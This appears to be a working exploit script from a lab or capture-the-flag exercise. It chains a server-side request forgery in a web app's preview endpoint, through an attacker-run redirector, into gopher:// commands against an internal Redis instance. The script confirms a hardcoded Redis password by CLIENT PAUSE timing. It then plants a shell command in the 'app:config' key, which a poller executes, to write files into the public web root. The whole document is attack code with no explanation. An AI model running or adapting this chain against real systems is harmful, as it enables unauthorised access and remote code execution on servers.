#!/usr/bin/env python3
import base64, urllib.parse, subprocess, sys, time
TARGET = "10.10.102.138"
REDIS_PW = "R3dis_Int3rnal_c4che"
def fire(cmds, show=False):
    payload = ("\r\n".join(cmds) + "\r\nQUIT\r\n").encode()
    g = "gopher://127.0.0.1:6379/_" + urllib.parse.quote_from_bytes(b"\r\n" + payload, safe="")
    u = base64.urlsafe_b64encode(g.encode()).decode().rstrip("=")
    url = f"http://{TARGET}/ajax?action_name=preview&url=" + urllib.parse.quote("http://10.10.0.186:8891/?u=" + u, safe="")
    t = time.time()
    r = subprocess.run(["curl", "-s", "-m", "15", url], capture_output=True, text=True)
    if show:
        print(r.stdout[:300])
    return time.time() - t
# AUTH check via CLIENT PAUSE timing
t = fire(["AUTH " + REDIS_PW, "CLIENT PAUSE 2500"])
print(f"AUTH+PAUSE: {t:.1f}s (>=3s = valid)")
t2 = fire(["AUTH wrongpw", "CLIENT PAUSE 2500"])
print(f"wrong+PAUSE: {t2:.1f}s")
# RCE: SET app:config to a command; the poller sources it within 60s
fire(["AUTH " + REDIS_PW, 'SET app:config "id > /opt/redback/cms/public/pwn.txt"'], show=True)
print("payload set, waiting for the poller tick...")
